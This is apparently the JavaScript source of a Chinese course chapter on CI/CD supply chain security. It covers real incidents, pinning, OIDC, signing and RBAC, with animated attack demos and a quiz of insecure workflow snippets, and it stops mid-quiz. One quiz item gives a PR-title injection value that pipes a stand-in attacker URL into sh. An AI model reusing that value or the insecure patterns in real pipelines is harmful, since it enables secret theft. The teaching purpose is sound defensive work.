(() => {
  const CS = window.CS, { el } = CS;

  CS.chapter({
    id: 'ops-security', line: 'D', no: 16, freq: 2,
    name: '流水线与供应链安全', short: '供应链安全', en: 'Supply Chain Security', kw: '供应链攻击 supply chain DevSecOps 安全左移 SBOM 签名 cosign Sigstore SLSA 来源证明 provenance OIDC 短期凭证 密钥管理 secret 泄露 轮换 RBAC ServiceAccount 最小权限 xz tj-actions npm 蠕虫 依赖混淆 锁文件 pull_request_target 脚本注入',
    sum: '攻击者不打你，打你信任的东西。流水线手里有全部的钥匙。',
    lead: '你写的代码只占很小一部分，其余是别人的包、别人的镜像、别人的插件。==攻破其中任何一个，就等于攻破了你==。',
    tldr: [
      '**供应链攻击**：不直接打你，而是在你用的包、插件、镜像里下毒。',
      '流水线能读代码、推镜像、改生产，==比大多数线上服务更值得保护==。',
      '第三方插件写**提交号**，不写标签。标签随时可以被改指向别的代码。',
      '外面来的 PR 用 {pull_request} 跑：==没有密钥，令牌只读==。',
      '不存长期密钥。用 **OIDC** 证明身份，换一个小时内过期的临时凭证。',
      '**SBOM** 说里面有什么，**签名**说谁发的，**来源证明**说怎么造的。',
      'RBAC 只有允许，没有禁止。==能建 Pod，就等于能读这个命名空间的所有密钥==。',
      '密钥泄露了，==先作废，再调查==。而且要一次全部换完。',
    ],
    body: String.raw`
## 你防住了自己，没防住你信任的东西

攻击者不必打进你的公司。你用的几百个依赖、十几个流水线插件、几个基础镜像，==只要打进其中一个就够了==。这叫**供应链攻击**。

下面四件都是真事：

| 什么时候 | 怎么进来的 | 学到什么 |
|---|---|---|
| 2024 年 3 月<br>xz 压缩库 | 一个人==认真贡献了两年多==，拿到维护权限，放进后门。其中一段只在发布包里，源码仓库里没有 | 要能证明，发布包是从哪份源码造出来的 |
| 2025 年 3 月<br>tj-actions 插件 | 多个版本标签被==改指向恶意提交==，把密钥打印进日志。超过 23000 个仓库在用它 | 引用插件写提交号，不写标签 |
| 2025 年 9 月<br>npm 蠕虫 | 偷到一个维护者的令牌，就自动往这个人的其他包里下毒，==自己传播==到 500 多个包 | 不用长期有效的令牌，装包时不随便跑脚本 |
| 2026 年 3 月<br>Trivy 扫描工具 | ==安全工具自己被攻破==，77 个标签里有 76 个被改 | 换密钥要一次换完。分几天换，没作废的那个可能会把新的也带出去 |

@demo ops-attack

:::warn 扫描没报警，不等于安全
扫描工具是拿==已经公布的漏洞名单==来比对的。xz 的后门在被人发现之前，不在任何名单上。它是有人觉得 SSH 登录慢了半秒，一路查下去才发现的。
:::

## 把流水线自己守好

- **权限先给最小**：{permissions} 默认只读，要写的任务单独放开
- **插件写 40 位提交号**。GitHub 在 2026 年 10 月正式推出了锁文件 {actions.lock}，==插件又用到的插件，也能一起锁住==
- **密钥只给需要它的那一步**，不要放在所有任务都能看到的地方
- **外面来的文字，不拼进脚本**。PR 标题、分支名都是陌生人写的
- **改流水线文件，也要评审**

@demo ops-holes

### 外面来的 PR，怎么跑测试

| 触发方式 | 用谁的流水线文件 | 有没有密钥 |
|---|---|---|
| {pull_request} | PR 里的 | ==没有==，令牌只读 |
| {pull_request_target} | 你默认分支上的 | ==有== |

第二种是给「自动打标签」这种活准备的：只跑自己的代码，所以可以给密钥。危险在于，有人在里面==又把 PR 的代码拿下来运行==，这就等于把钥匙交给了陌生人。

太多项目栽在这里，所以 GitHub 在 2026 年改了默认值：{actions/checkout} 从 v7 起，拒绝在这种任务里拉取外来仓库的 PR；从 12 月 2 日起，==公开仓库默认不再响应这种触发==，要用得自己写规则放行。

## 不再保存密码

最不容易泄露的密码，是==根本不存在的密码==。

以前是在云上建一个密钥，存进流水线的设置里。它一直有效，没有人敢换，泄露了往往几个月以后才发现。

现在用 **OIDC**：流水线每次运行，先向平台要一份==签过名的身份证明==，再拿它去云上换一个很快过期的凭证。

@demo ops-oidc

安不安全，全看==云那一边的条件怎么写==。写宽了，等于给陌生人开门：

@demo ops-sub

:::tip 2026 年 7 月 15 日以后新建的仓库
身份证明里会带上永远不变的编号，比如 {repo:acme@1001/shop@2002:…}。这样就算名字被别人重新注册了，也冒充不了。
:::

## 怎么证明，这个镜像是我们造的

| | 回答什么问题 | 好比 |
|---|---|---|
| **SBOM** 物料清单 | ==里面有什么== | 包装上的配料表 |
| **签名** | ==谁发的，有没有被改过== | 封口贴 |
| **来源证明** | ==用哪份源码、在哪里造的== | 生产批次记录 |

三样都有了，还差最后一步：==得有人检查==。在集群的[准入关口](#ops-k8s)装一个检查器（Kyverno、Sigstore policy-controller），不是我们的流水线签的，一律不让进。

### 一个新漏洞公布了，我们中招了吗

@demo ops-sbom

### SLSA：构建过程有多可信

| 级别 | 要求 | 能防什么 |
|---|---|---|
| L1 | 有来源证明 | 防弄错，==不防伪造== |
| L2 | 由托管的构建平台生成，并且签名 | 造好以后被调包 |
| L3 | 构建平台本身也加固过 | 构建的过程中被动手脚 |

:::deep 签名现在不用自己保管私钥了
Sigstore 的做法：临时生成一对钥匙，用 OIDC 身份换一张==只有 10 分钟有效==的证书，签完就把私钥扔掉。这次签名会记进一本公开的、==只能往后加、不能改==的账本。

以后核对的不是「有没有那把钥匙」，而是「当时签名的，是不是 acme/shop 仓库的发布流水线」。
:::

## 进了集群，权限也要刚好够用

**RBAC** 分两半：**Role** 写能对什么资源做什么，**RoleBinding** 把它交给谁。规则==只有允许，没有禁止==：没写就是不行，写多了只能回去改那条规则。

@demo ops-rbac

:::warn 这几个权限，比看起来大得多
- {list secrets}：==列出来的时候，内容也一起给你了==
- {create pods}：可以把任何密钥挂进自己建的 Pod 里读，还能借用这个命名空间里任何一个服务账号
- {create pods/exec}：能进别人的容器
- {*}：连以后才会有的资源，都包括在内
:::

程序也有身份，叫 **ServiceAccount**。不需要访问集群 API 的 Pod（大多数业务都是），把 {automountServiceAccountToken} 设成 false，被攻破了也拿不到令牌。

## 依赖：慢一点，反而安全

- **锁文件要提交**，流水线用 {npm ci} 这类==照着装、对不上就报错==的命令
- **新版本先等几天**。毒包一般很快会被发现、下架。pnpm 11 起默认等一天，npm 要自己设 {min-release-age}
- **装包的时候不跑脚本**。npm 从 v12（2026 年 7 月）起默认不跑，确实需要的，逐个批准
- **内部的包加上自己的前缀**，比如 {@acme/utils}，并且把这个名字在公网上占住。否则别人注册一个同名的包，你就可能装错，这叫**依赖混淆**
- **升级走 PR**：机器人来提，测试和人来把关
`,
    myths: [
      { s: '引用第三方插件时写 v4 这样的版本标签，就能保证每次跑的是同一份代码。', v: false, w: '标签只是一个可以移动的指针。仓库被攻破以后，==v4 可以在一分钟内指向别的代码，而你的仓库一个字都没变==。要写 40 位提交号，或者用锁文件。' },
      { s: '只给了 list secrets，没给 get，这个人就看不到密钥的内容。', v: false, w: '列表的返回结果里==带着每一条的完整内容==，watch 也一样。Kubernetes 的文档专门提醒了这一点。' },
      { s: '镜像有签名，只能说明是谁发的、没被改过，不能说明它没有漏洞。', v: true, w: '签名管的是来历。==一个有漏洞的镜像，照样可以签得好好的==。有没有漏洞，要靠 SBOM 和扫描。' },
      { s: '发现密钥泄露，要先查清楚被谁用过，再作废，免得影响线上。', v: false, w: '顺序反了。==先作废，再调查==。你查的每一分钟，对方都在用它。平时就要练习换密钥，换起来才不会怕。' },
    ],
    qa: [
      { lv: 3, q: '什么是供应链攻击？怎么防？', a: '攻击者不直接打你，而是在你信任的东西里下毒：依赖包、流水线插件、基础镜像、构建机器。\n\n按环节来防：\n1. **依赖**：锁文件、新版本等几天、不跑安装脚本\n2. **流水线**：插件固定到提交号，权限最小，外来的 PR 不给密钥\n3. **凭证**：用 OIDC 换短期凭证，不存长期密钥\n4. **产物**：生成 SBOM、签名，部署时检查\n5. **运行时**：网络只放行需要的出口，==就算中毒了，也送不出去==', f: [
        { q: '能举一个真实的例子吗？', a: '2025 年 3 月的 tj-actions：一个很多人用的流水线插件，仓库被攻破，==多个版本标签被改指向一个恶意提交==。所有写标签的流水线，下一次运行就执行了恶意代码，密钥被打印进公开的日志。写提交号的不受影响。' },
        { q: '你们的依赖那么多，怎么看得过来？', a: '不可能逐个看。靠规则：锁住版本，自动扫描，新版本延迟几天，依赖尽量少引。再加上==假设总有一天会中招==：构建机器上没有值钱的密钥，出口网络有限制，损失就有限。' },
      ] },
      { lv: 3, q: '流水线要部署到云上，密钥怎么管理？', a: '最好是==不存密钥==，用 OIDC：\n\n1. 在云上配置一条信任：只相信某个仓库的某个环境\n2. 任务运行时，平台签发一份身份证明，写着是哪个仓库、哪个分支\n3. 云验证签名和内容，返回一个临时凭证，==AWS 默认一小时后失效==\n\n仓库里没有任何密码，也就没有什么可以泄露。', f: [
        { q: '云怎么知道这份证明是真的？', a: '它是一个 JWT，由平台的私钥签名。云从平台公开的地址拿到公钥来验证，再检查三样：==签发者、给谁用的（aud）、是谁（sub）==。缺了 sub 这个条件，任何一个 GitHub 用户的流水线都能换到你的凭证。\n\nAWS 现在新建或修改这种规则时，会强制要求写 sub，而且不能只写一个星号。==但是以前建好的不会重新检查==，要自己翻出来看一遍。' },
        { q: '有的系统不支持 OIDC，只能用密码呢？', a: '放进专门的密钥管理系统，运行时去取，不落盘。再加上：每个任务用不同的、权限尽量小；==定期自动更换==；谁在什么时候取过，都有记录。' },
        { q: '临时凭证被偷了，不是一样能用吗？', a: '一小时内可以。但是对方得==正好在那一小时里动手==，而且权限只限这条流水线。长期密钥是偷到以后，想什么时候用都行。' },
      ] },
      { lv: 2, q: '开源项目怎么安全地跑外部贡献者的 PR？', a: '用 {pull_request} 触发。来自外部仓库的 PR，==拿不到密钥，令牌也是只读的==，随便它跑什么。\n\n如果还需要写评论、传报告，拆成两条：第一条没有权限，只跑代码、产出结果文件；第二条有权限，==只读取那个文件，绝不运行 PR 里的任何东西==。', f: [
        { q: '第二条读结果文件，就一定安全吗？', a: '文件的内容也是陌生人能控制的，要==当作数据，不当作代码==：不能把里面的文字拼进命令，写进评论前要检查格式。' },
        { q: '为什么连 npm install 都不能在有密钥的任务里跑？', a: '因为 PR 可以改 {package.json}，加一个安装脚本，或者换掉一个依赖。==安装、构建、测试，本质上都是在运行对方的代码==。' },
      ] },
      { lv: 2, q: 'SBOM、签名、SLSA 分别解决什么问题？', a: '- **SBOM**：一份清单，列出镜像里每一个组件和版本。新漏洞公布时，==几秒钟就知道哪些服务中招==\n- **签名**：证明是谁发的，中途没有被调包\n- **SLSA**：给「构建过程有多可信」分级。L1 有记录，L2 记录有平台签名，L3 构建平台也加固过\n\n合起来就是：里面有什么、谁做的、怎么做的。', f: [
        { q: '只在流水线里扫描镜像，够不够？', a: '不够。今天扫没有问题，==明天就可能公布新漏洞==，而镜像已经在线上跑了。所以要定期重新扫描线上正在用的那些，SBOM 让这件事变得很快。' },
        { q: '扫出来几百个漏洞，怎么办？', a: '先排序：能不能被外面碰到、有没有公开的攻击方法、代码有没有真的调用到。==从换一个小的基础镜像开始==，往往一下子就少掉一大片，因为很多漏洞来自根本用不到的系统包。' },
      ] },
      { lv: 3, q: 'Kubernetes 的 RBAC 是怎么工作的？', a: '四种对象，两两一组：\n- **Role**：在一个命名空间里，能对哪些资源做哪些动作。**ClusterRole** 是全集群的\n- **RoleBinding**：把角色交给用户、组或 ServiceAccount。**ClusterRoleBinding** 对所有命名空间生效\n\n规则==只能加，不能减==，多个角色取并集。检查用 {kubectl auth can-i create pods --as 某人}。', f: [
        { q: '有 get pods 的权限，能看日志吗？', a: '不能。日志是==单独的一项 {pods/log}==，进容器是 {pods/exec}。写 {pods} 不包含这些子资源。' },
        { q: '怎么禁止某个人删除某样东西？', a: 'RBAC 里写不出「禁止」。只能是不给他删除的权限。如果他是从别的角色那里得到的，就要去改那个角色。需要更细的规则，比如「不能删带某个标签的」，要用[准入检查](#ops-k8s)。' },
        { q: '开发同事说「给我个 admin 吧，不然总是报错」，怎么办？', a: '先看报的是哪一条：403 的提示里写得很清楚，==缺哪一项就加哪一项==。临时排查可以给一个几小时后自动失效的权限。长期给最大权限，等于他的电脑中毒，整个集群就没了。' },
      ] },
      { lv: 3, q: '发现密钥泄露了，你怎么处理？', a: '1. **马上作废**，换上新的。==同一批相关的要一起换完==，分开换，旧的可能会把新的也带出去\n2. **查用过没有**：看访问日志，从泄露的那一刻开始，有没有陌生的地址、奇怪的操作\n3. **看影响**：这个密钥能碰到什么数据，需不需要通知\n4. **清理**：从日志、[Git 历史](#ops-git)、镜像层里删掉\n5. **改根本**：换成短期凭证，打开推送拦截\n\n删掉提交不算处理，==推上去的那一刻，就要当作已经被人看到==。', f: [
        { q: '作废以后线上挂了怎么办？', a: '所以密钥要支持==两把同时有效==：先发新的，让所有服务切过去，确认旧的没有人用了，再作废。平时每个季度换一次，练熟了，出事的时候才敢换。但是如果已经确认正在被滥用，==宁可挂几分钟，也要马上作废==。' },
      ] },
      { lv: 1, q: '安全检查加多了，发布会变慢，怎么平衡？', a: '把检查放在==最早、最便宜的地方==，这就叫安全左移：写代码时编辑器提示，提交前扫密钥，PR 里扫依赖，都在几十秒内完成。慢的深度扫描放到夜里跑，不挡发布。\n\n再分级：==严重的才拦住，一般的只提醒==，并且给出怎么修。误报太多的规则要关掉，否则大家会习惯性地跳过全部检查。', f: [
        { q: 'DevSecOps 和安全团队是什么关系？', a: '安全团队负责做好工具和默认值：安全的基础镜像、写好的流水线模板、合理的权限模板。开发直接用，==不用懂那么多，也不容易出错==。而不是每次发布前去找他们盖章。' },
      ] },
    ],
    refs: [
      ['GitHub：安全地使用 Actions', 'https://docs.github.com/en/actions/reference/security/secure-use'],
      ['GitHub：安全地使用 pull_request_target', 'https://docs.github.com/en/actions/reference/security/securely-using-pull_request_target'],
      ['GitHub 公告：公开仓库默认拦截 pull_request_target', 'https://github.blog/changelog/2026-11-02-pull_request_target-blocked-by-default-december-2/'],
      ['GitHub 公告：工作流锁文件正式可用', 'https://github.blog/changelog/2026-10-28-github-actions-workflow-lockfiles-are-generally-available'],
      ['GitHub：OpenID Connect 参考', 'https://docs.github.com/en/actions/reference/security/oidc'],
      ['AWS：信任 GitHub 时，对 sub 条件的检查', 'https://docs.aws.amazon.com/IAM/latest/UserGuide/id_roles_create_for-idp_oidc.html'],
      ['tj-actions 事件公告', 'https://github.com/advisories/GHSA-mrrh-fwg8-r2c3'],
      ['CISA：npm 蠕虫警报', 'https://www.cisa.gov/news-events/alerts/2025/09/23/widespread-supply-chain-compromise-impacting-npm-ecosystem'],
      ['Trivy 事件公告', 'https://github.com/aquasecurity/trivy/security/advisories/GHSA-69fq-xp46-6x23'],
      ['xz 后门的首次披露', 'https://www.openwall.com/lists/oss-security/2024/03/29/4'],
      ['xz 事件时间线', 'https://research.swtch.com/xz-timeline'],
      ['npm v12 的变化', 'https://github.blog/changelog/2026-06-24-upcoming-breaking-changes-for-npm-v12/'],
      ['SLSA 1.2：构建级别', 'https://slsa.dev/spec/v1.2/build-track-basics'],
      ['Sigstore：安全模型', 'https://docs.sigstore.dev/about/security/'],
      ['Kubernetes：RBAC 的最佳实践', 'https://kubernetes.io/docs/concepts/security/rbac-good-practices/'],
    ],
  });

  /* ---------- 四种手法 ---------- */
  const say = (s, t, tone) => { s.n.st.label(t).tone(tone); }, flash = async (s, n, tone, sub) => { n.tone(tone); if (sub !== undefined) n.sub(sub); if (!s.instant) await (tone === 'red' ? n.shake() : n.pulse(1)); };
  const ATK = {
    dep: { off: [
      { t: '偷到一个维护者的令牌', d: '攻击者用它发布了一个新版本，里面多了一段安装脚本。==包的名字没有变，下载量依然很高==。', async run(s) { await s.fly(s.n.hack, s.n.pub, { label: 'utils 1.4.3（有毒）', tone: 'red', ms: 800 }); s.n.pub.tone('red').sub('最新版 1.4.3'); say(s, '毒包已经上架', 'red'); } },
      { t: '流水线装包，自动选了最新版', d: '{package.json} 里写的是「1.4 以上都行」，流水线用的是 {npm install}，于是装到了刚发布的 1.4.3。', async run(s) { await s.fly(s.n.repo, s.n.ci, { label: '开始构建', tone: 'blue', ms: 550 }); await s.fly(s.n.pub, s.n.ci, { label: 'utils 1.4.3', tone: 'red', ms: 700 }); say(s, '装到了毒包', 'red'); } },
      { t: '安装脚本自动运行', d: '装包的时候会执行包里自带的脚本。它把环境变量、配置文件里的密钥全部读走。==测试都还没开始跑==。', async run(s) { await flash(s, s.n.ci, 'red', '正在运行恶意脚本'); await s.fly(s.n.ci, s.n.hack, { label: '全部密钥', tone: 'red', ms: 900 }); s.n.hack.sub('拿到了密钥'); say(s, '密钥被偷走了', 'red'); } },
      { t: '用你的令牌，继续下毒', d: '偷到的密钥里，有你发布包用的令牌。攻击者用它往你的包里也放一份。==2025 年的 npm 蠕虫，就是这样自动滚到 500 多个包的==。', async run(s) { await s.fly(s.n.hack, s.n.pub, { label: '你的包 2.0.1（有毒）', tone: 'red', ms: 900 }); say(s, '你也成了传染源', 'red'); } },
    ], on: [
      { t: '同样的毒包上架了', d: '你管不了别人的包会不会出事。', async run(s) { await s.fly(s.n.hack, s.n.pub, { label: 'utils 1.4.3（有毒）', tone: 'red', ms: 800 }); s.n.pub.tone('red').sub('最新版 1.4.3'); say(s, '毒包已经上架', 'red'); } },
      { t: '照着锁文件装，还是 1.4.2', d: '流水线用 {npm ci}，锁文件里写的是哪个版本、内容的哈希是多少，就装哪个。==别人发了新版本，和你没有关系==。', async run(s) { await s.fly(s.n.repo, s.n.ci, { label: '锁文件：1.4.2', tone: 'blue', ms: 550 }); await s.fly(s.n.pub, s.n.ci, { label: 'utils 1.4.2', tone: 'green', ms: 700 }); say(s, '装的是旧版本，没事', 'green'); } },
      { t: '就算装到了，脚本也不会自动跑', d: 'npm 从 v12 起，默认不运行依赖自带的安装脚本，要用的必须写进批准名单。', async run(s) { await flash(s, s.n.ci, 'green', '安装脚本：不运行'); s.check(476, 226); say(s, '第二道防线', 'green'); } },
      { t: '过几天再升级', d: '升级机器人设成「发布满 3 天才提 PR」。等到那一天，1.4.3 早就被发现、下架了。==你升到的是修好的 1.4.4==。', async run(s) { s.n.pub.tone('green').sub('1.4.3 已下架，最新 1.4.4'); await s.fly(s.n.pub, s.n.repo, { label: 'PR：升级到 1.4.4', tone: 'green', ms: 900 }); say(s, '慢几天，躲过去了', 'green'); } },
    ] },
    tag: { off: [
      { t: '拿到插件仓库的写权限', d: '攻击者没有发布新版本，而是把已有的 v4 标签==改指向一个恶意提交==。改标签不会有任何通知。', async run(s) { await s.fly(s.n.hack, s.n.pub, { label: '把 v4 指向恶意提交', tone: 'red', ms: 800 }); s.n.pub.tone('red').sub('v4 → 恶意提交'); say(s, '标签被改了', 'red'); } },
      { t: '你的流水线照常运行', d: '配置里写的是 {uses: x/scan@v4}，每次运行都去取 v4 现在指向的代码。==你的仓库一个字都没有改==。', async run(s) { await s.fly(s.n.repo, s.n.ci, { label: '一次普通的提交', tone: 'blue', ms: 550 }); await s.fly(s.n.pub, s.n.ci, { label: 'scan@v4', tone: 'red', ms: 700 }); say(s, '拉到了恶意代码', 'red'); } },
      { t: '它和你的其他步骤，在同一台机器上', d: '插件能直接读构建进程的内存，把用过的密钥都找出来。==就算你没有把密钥传给它==。', async run(s) { await flash(s, s.n.ci, 'red', '内存被翻了一遍'); say(s, '密钥被找到了', 'red'); } },
      { t: '密钥被送走', d: '有的直接发到自己的服务器，有的打印进日志。公开仓库的日志，==谁都可以看==。', async run(s) { await s.fly(s.n.ci, s.n.hack, { label: '全部密钥', tone: 'red', ms: 900 }); s.n.hack.sub('拿到了密钥'); say(s, '2025 年 3 月，这样的事真的发生了', 'red'); } },
    ], on: [
      { t: '标签一样被改了', d: '插件的仓库被攻破，这件事你阻止不了。', async run(s) { await s.fly(s.n.hack, s.n.pub, { label: '把 v4 指向恶意提交', tone: 'red', ms: 800 }); s.n.pub.tone('red').sub('v4 → 恶意提交'); say(s, '标签被改了', 'red'); } },
      { t: '你写的是提交号，取到的还是旧代码', d: '{uses: x/scan@8f3c…（40 位）}。提交号是根据内容算出来的，==内容变了，号码一定会变==，所以没有办法偷换。', async run(s) { await s.fly(s.n.repo, s.n.ci, { label: '一次普通的提交', tone: 'blue', ms: 550 }); await s.fly(s.n.pub, s.n.ci, { label: 'scan@8f3c…', tone: 'green', ms: 700 }); s.check(476, 226); say(s, '还是原来那份代码', 'green'); } },
      { t: '再限制一下，它能拿到什么', d: '这个任务的权限只给「读代码」，密钥只传给真正需要的那一步。==就算有一天真的中招，也偷不到什么==。', async run(s) { await flash(s, s.n.ci, 'green', '只能读代码'); say(s, '第二道防线', 'green'); } },
      { t: '想升级，走 PR', d: '机器人发现有新版本，提一个 PR，把提交号换成新的，旁边注释写着版本。==有人看过，才会生效==。', async run(s) { await s.fly(s.n.pub, s.n.repo, { label: 'PR：换成新的提交号', tone: 'green', ms: 900 }); say(s, '改动看得见', 'green'); } },
    ] },
    pr: { off: [
      { t: '提一个看起来很普通的 PR', d: '标题是「修一个错别字」，里面顺手改了 {Makefile}。公开仓库，==任何人都可以提==。', async run(s) { await s.fly(s.n.hack, s.n.repo, { label: 'PR：改了 Makefile', tone: 'red', ms: 800 }); say(s, '来了一个 PR', 'yellow'); } },
      { t: '自动触发，而且带着密钥', d: '流水线用的是 {pull_request_target}，因为维护者想让测试能用到私有仓库的密码。', async run(s) { await s.fly(s.n.repo, s.n.ci, { label: '带密钥的任务', tone: 'orange', ms: 600 }); say(s, '没有人点过同意', 'yellow'); } },
      { t: '把 PR 的代码拿下来，运行测试', d: '{make test} 执行的，是==攻击者写的 Makefile==。拿下来不危险，运行才危险。', async run(s) { await flash(s, s.n.ci, 'red', '在运行陌生人的代码'); say(s, '陌生人的代码，拿着你的钥匙', 'red'); } },
      { t: '密钥被送走', d: '整个过程几十秒。攻击者接着把 PR 关掉，==看起来什么都没有发生==。', async run(s) { await s.fly(s.n.ci, s.n.hack, { label: '全部密钥', tone: 'red', ms: 900 }); s.n.hack.sub('拿到了密钥'); say(s, '密钥被偷走了', 'red'); } },
    ], on: [
      { t: '同样的 PR', d: '你没有办法不让别人提 PR。', async run(s) { await s.fly(s.n.hack, s.n.repo, { label: 'PR：改了 Makefile', tone: 'red', ms: 800 }); say(s, '来了一个 PR', 'yellow'); } },
      { t: '用 pull_request 触发：两手空空', d: '来自外部仓库的 PR，这种触发方式==拿不到任何密钥，令牌也是只读的==。', async run(s) { s.n.ci.sub('没有密钥').tone('gray'); await s.fly(s.n.repo, s.n.ci, { label: '没有密钥的任务', tone: 'green', ms: 600 }); say(s, '机器是空的', 'green'); } },
      { t: '代码照样跑，但是没有东西可偷', d: '测试结果正常显示。机器用完就销毁，留不下后门。', async run(s) { await s.fly(s.n.ci, s.n.hack, { label: '空的', tone: 'gray', ms: 800 }); s.check(476, 226); say(s, '什么也没偷到', 'green'); } },
      { t: '看过、合并以后，才进带密钥的环境', d: '评审的人会看到那个 {Makefile} 的改动。==从陌生人到有权限之间，必须隔着一个人==。', async run(s) { s.n.ci.sub('手里有密钥').tone('orange'); await s.fly(s.n.repo, s.n.ci, { label: '已评审、已合并', tone: 'green', ms: 700 }); say(s, '人工把关之后才放行', 'green'); } },
    ] },
    img: { off: [
      { t: '偷到镜像仓库的密码', d: '攻击者推了一个镜像，标签还是 v2.3。==同一个名字，内容已经不是原来那个==。', async run(s) { await s.fly(s.n.hack, s.n.reg, { label: 'shop:v2.3（换过的）', tone: 'red', ms: 900 }); s.n.reg.tone('red').sub('v2.3 被覆盖'); say(s, '标签还在，内容换了', 'red'); } },
      { t: '某个 Pod 被重新创建', d: '半夜一台机器坏了，集群在新机器上重建 Pod，去拉 {shop:v2.3}。', async run(s) { await s.fly(s.n.reg, s.n.prod, { label: 'shop:v2.3', tone: 'red', ms: 700 }); await flash(s, s.n.prod, 'red', '其中一个是坏的'); say(s, '混进去了一个', 'red'); } },
      { t: '在生产环境里运行', d: '它和正常的 Pod 一模一样地处理请求，顺便把用户数据抄走一份。', async run(s) { await s.fly(s.n.prod, s.n.hack, { label: '用户数据', tone: 'red', ms: 1000 }); s.n.hack.sub('拿到了用户数据'); say(s, '数据被偷走了', 'red'); } },
      { t: '而且很难发现', d: '发布记录里没有这一次，版本号没有变，流水线也是绿的。==看上去一切正常==。', async run(s) { if (!s.instant) await s.n.reg.pulse(2); say(s, '所有记录都看不出问题', 'red'); } },
    ], on: [
      { t: '同样的密码被偷了', d: '同样推了一个假的 v2.3。', async run(s) { await s.fly(s.n.hack, s.n.reg, { label: 'shop:v2.3（换过的）', tone: 'red', ms: 900 }); s.n.reg.tone('red').sub('v2.3 被覆盖'); say(s, '标签还在，内容换了', 'red'); } },
      { t: '集群先看签名，再放行', d: '准入检查要求：必须有我们发布流水线的签名。假镜像没有，==攻击者有仓库的密码，但是冒充不了那条流水线==。', async run(s) { await s.fly(s.n.reg, s.n.prod, { label: 'shop:v2.3', tone: 'red', ms: 800, lost: 0.55 }); say(s, '没有签名，拒绝', 'green'); } },
      { t: '其他 Pod 继续服务，告警响了', d: '新的那个起不来，旧的不受影响。「镜像校验失败」是很明确的信号，值得半夜打电话。', async run(s) { await flash(s, s.n.prod, 'green', '旧的都还在'); s.check(926, 226); say(s, '拦住了，而且被发现了', 'green'); } },
      { t: '从源头再堵一层', d: '仓库打开「标签不许覆盖」，部署时写摘要而不是标签，推镜像用临时凭证。三样里==任何一样都能让第一步就失败==。', async run(s) { s.n.reg.tone('green').sub('标签不许覆盖'); await s.fly(s.n.hack, s.n.reg, { label: 'shop:v2.3', tone: 'red', ms: 800, lost: 0.7 }); say(s, '第一步就失败', 'green'); } },
    ] },
  };
  CS.demo('ops-attack', {
    title: '攻击者是怎么进来的', size: [980, 360], minW: 760, intro: '四种真实发生过的手法。先看没有防护会怎样，再打开防护，看它停在哪一步。',
    options: [{ key: 'm', label: '手法', choices: [['dep', '依赖里下毒'], ['tag', '插件标签被改'], ['pr', '外来的 PR'], ['img', '镜像被替换']] }, { key: 'g', label: '防护', choices: [['off', '没有'], ['on', '有']] }],
    setup(s, o) {
      s.n.hack = s.host(130, 80, 'hacker', { label: '攻击者', sub: ' ', tone: 'red' }); if (o.m === 'dep' || o.m === 'tag') s.n.pub = s.host(430, 80, 'cloud', { label: o.m === 'dep' ? '公共的包仓库' : '别人的插件仓库', sub: o.m === 'dep' ? '最新版 1.4.2' : 'v4 → 正常的提交', tone: 'gray' });
      s.n.repo = s.host(130, 260, 'file', { label: '我们的代码', tone: 'blue' }); s.n.ci = s.host(430, 260, 'gear', { label: '流水线', sub: '手里有密钥', tone: 'orange' }); s.n.reg = s.host(680, 260, 'box', { label: '镜像仓库', sub: ' ', tone: 'purple' }); s.n.prod = s.host(880, 260, 'server', { label: '生产集群', sub: ' ', tone: 'green' });
      s.link(s.n.repo, s.n.ci); s.link(s.n.ci, s.n.reg); s.link(s.n.reg, s.n.prod); if (s.n.pub) { s.link(s.n.hack, s.n.pub, { dash: true, tone: 'gray' }); s.line(430, 144, 430, 228, { dash: true, tone: 'gray', lw: 1.8 }); } else if (o.m === 'pr') s.line(130, 144, 130, 228, { dash: true, tone: 'gray', lw: 1.8 }); else s.link(s.n.hack, s.n.reg, { dash: true, tone: 'gray' }); s.n.st = s.chip(770, 80, '一切正常', { tone: 'green', size: 16, w: 330 });
    },
    steps: o => ATK[o.m][o.g],
  });

  /* ---------- 找漏洞 ---------- */
  CS.demo('ops-holes', { type: 'widget', title: '这份流水线，洞在哪里', intro: '六段真实项目里常见的写法。', mount(root) {
    CS.caseQuiz(root, [
      ['on: pull_request_target\nsteps:\n  - run: gh pr checkout ${{ github.event.number }}\n  - run: npm ci && npm test', ['没有用缓存，会很慢', '任何人提一个 PR，都能在带密钥的机器上运行自己的代码', '测试应该放在构建后面'], 1, '{npm test} 执行的，是 PR 里写的命令。{actions/checkout} 的新保护==管不到自己用命令拉代码的写法==。', '改用 {pull_request}。需要写评论的，拆成两条流水线，第二条只读结果文件。'],
      ['- name: 检查标题\n  run: echo "标题是 ${{ github.event.pull_request.title }}"', ['标题太长会报错', '在标题里写命令，就会被执行', '没有给这一步设超时'], 1, '平台是==先把文字填进脚本，再交给 shell==。标题写成 {"; curl 坏人的网址 | sh; "} 就中招了。', '先放进环境变量 {TITLE}，脚本里写 {"$TITLE"}。这时它只是一段文字，不会被当成命令。'],
      ['- uses: some-user/upload@v2\n  with:\n    key: ${{ secrets.DEPLOY_KEY }}', ['v2 随时可以被改指向别的代码，而它拿得到部署密钥', '密钥的名字不规范', '应该用最新的 main 分支'], 0, '标签是可以移动的。写 main 更糟，==对方每次提交都会直接影响你==。', '写成 40 位提交号，后面注释版本：{@8f3c… # v2.1.0}。或者用锁文件。'],
      ['env:\n  AWS_SECRET_ACCESS_KEY: ${{ secrets.AWS_KEY }}\njobs:\n  test:   …\n  build:  …\n  deploy: …', ['测试、构建里用到的每一个依赖，都能看到生产的密钥', '环境变量的名字太长', '应该直接写在代码里'], 0, '写在最外面，就是==所有任务都能读到==。测试里随便一个包被下毒，密钥就没了。', '只放在 {deploy} 里。更好的是换成 OIDC，根本不存这个密钥。'],
      ['ARG NPM_TOKEN\nRUN echo "//registry.npmjs.org/:_authToken=$NPM_TOKEN" > .npmrc \\\n && npm ci && rm .npmrc', ['已经删掉了 .npmrc，没有问题', '应该分成三个 RUN 来写', '用 docker history 就能看到令牌'], 2, '构建参数会==记在镜像的历史里==，谁拿到镜像都能看到。分成三个 RUN 更糟，文件会永远留在中间那一层。', '用 {RUN --mount=type=secret}，它只在这一步出现，不进任何一层。'],
      ['# 公开仓库\non: pull_request\njobs:\n  test:\n    runs-on: self-hosted   # 公司机房里的机器', ['自建的机器比较慢', '外面的人提 PR，就能在公司内网里运行代码', '应该改成 main 分支触发'], 1, '虽然没有密钥，但是这台机器==在内网里==，能碰到很多东西，而且用完不会自动清空，可以留下后门。', '公开仓库用平台提供的一次性机器。自建的，要每个任务一台新的，并且和内网隔开。'],
